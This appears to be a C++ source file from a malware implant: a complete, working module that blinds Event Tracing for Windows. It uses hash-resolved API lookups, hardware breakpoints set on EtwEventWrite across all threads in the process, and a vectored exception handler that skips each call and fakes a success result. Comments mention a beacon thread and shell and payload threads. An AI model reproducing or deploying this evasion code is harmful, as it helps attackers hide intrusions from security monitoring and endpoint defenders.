#include <windows.h>
#include <evntprov.h>
#include <tlhelp32.h>
#include "api_resolver/resolver.h"

static PVOID g_EtwEventWrite = nullptr;
static bool  g_vehInstalled = false;

/* 0 = not initialized, 1 = ready, 2 = failed */
static volatile LONG g_etwState = 0;

LONG WINAPI VEHandler(PEXCEPTION_POINTERS pExceptionInfo) {
    if (pExceptionInfo->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP)
        return EXCEPTION_CONTINUE_SEARCH;

    if (!g_EtwEventWrite)
        return EXCEPTION_CONTINUE_SEARCH;

    PCONTEXT ctx = pExceptionInfo->ContextRecord;

    if ((ctx->Dr6 & 0x1) &&
        (ctx->Rip == (DWORD64)g_EtwEventWrite ||
         ctx->Rip - 1 == (DWORD64)g_EtwEventWrite)) {
        /* Pretend EtwEventWrite returned STATUS_SUCCESS: the call was a
         * normal `call`, so [rsp] is the return address. */
        ctx->Rax = 0;
        ctx->Rip = *(DWORD64*)ctx->Rsp;
        ctx->Rsp += 8;
        ctx->Dr6 = 0;
        return EXCEPTION_CONTINUE_EXECUTION;
    }

    return EXCEPTION_CONTINUE_SEARCH;
}

static bool SetHWBPOnThread(HANDLE hThread, PVOID Address, int regIndex) {
    if (!hThread || !Address) return false;
    if (regIndex != 0 && regIndex != 1) return false;

    CONTEXT ctx = {};
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;

    if (!GetThreadContext(hThread, &ctx))
        return false;

    DWORD_PTR* dr = (regIndex == 0) ? &ctx.Dr0 : &ctx.Dr1;
    *dr = reinterpret_cast<DWORD_PTR>(Address);

    /* Local enable bit for DR0/DR1. */
    int shift = regIndex * 2;
    ctx.Dr7 = (ctx.Dr7 & ~(0x3ull << shift)) | (0x1ull << shift);

    /* RW/LEN = 00/00: execute breakpoint, 1 byte. */
    int rwLenShift = 16 + (regIndex * 4);
    ctx.Dr7 &= ~(0xFull << rwLenShift);

    ctx.Dr6 = 0;

    return SetThreadContext(hThread, &ctx) != FALSE;
}

bool SetHWBP(PVOID Address, int regIndex) {
    return SetHWBPOnThread(GetCurrentThread(), Address, regIndex);
}

/* Apply the ETW breakpoint to one already-existing thread of this process. */
static void PatchThreadByID(DWORD threadId) {
    if (!g_EtwEventWrite) return;
    if (threadId == GetCurrentThreadId()) return;

    HANDLE hThread = OpenThread(
        THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT | THREAD_SET_CONTEXT,
        FALSE,
        threadId);
    if (!hThread) return;

    DWORD prevSuspend = SuspendThread(hThread);
    if (prevSuspend != (DWORD)-1) {
        (void)SetHWBPOnThread(hThread, g_EtwEventWrite, 0);
        ResumeThread(hThread);
    }

    CloseHandle(hThread);
}

/* Enumerate every thread that already exists in our process. */
static void PatchExistingThreads(void) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) return;

    THREADENTRY32 te = {};
    te.dwSize = sizeof(te);

    DWORD selfPid = GetCurrentProcessId();

    if (Thread32First(snap, &te)) {
        do {
            if (te.th32OwnerProcessID == selfPid)
                PatchThreadByID(te.th32ThreadID);
        } while (Thread32Next(snap, &te));
    }

    CloseHandle(snap);
}

bool etwpatching() {
    LONG state = InterlockedCompareExchange(&g_etwState, 0, 0);
    if (state == 1) return g_EtwEventWrite != nullptr;
    if (state == 2) return false;

    /* B3 fix: actually resolve ntdll!EtwEventWrite. */
    if (!g_EtwEventWrite) {
        PVOID hNtdll = GetModuleBaseByHash(H_NTDLL_DLL, false);
        if (!hNtdll) {
            InterlockedExchange(&g_etwState, 2);
            return false;
        }

        g_EtwEventWrite = GetExportByHash(hNtdll, H_ETWEVENTWRITE);
        if (!g_EtwEventWrite) {
            InterlockedExchange(&g_etwState, 2);
            return false;
        }
    }

    if (!g_vehInstalled) {
        if (!AddVectoredExceptionHandler(1, VEHandler)) {
            InterlockedExchange(&g_etwState, 2);
            return false;
        }
        g_vehInstalled = true;
    }

    /* Current thread (main / BeaconThread). */
    if (!SetHWBP(g_EtwEventWrite, 0)) {
        InterlockedExchange(&g_etwState, 2);
        return false;
    }

    /* B4 fix: existing worker/shell/payload threads too. New threads should
     * call EtwPatchCurrentThread() from their entry point. */
    PatchExistingThreads();

    InterlockedExchange(&g_etwState, 1);
    return true;
}

/* Call from any newly created thread's entry point. */
bool EtwPatchCurrentThread() {
    if (!g_EtwEventWrite || !g_vehInstalled)
        return false;
    return SetHWBP(g_EtwEventWrite, 0);
}
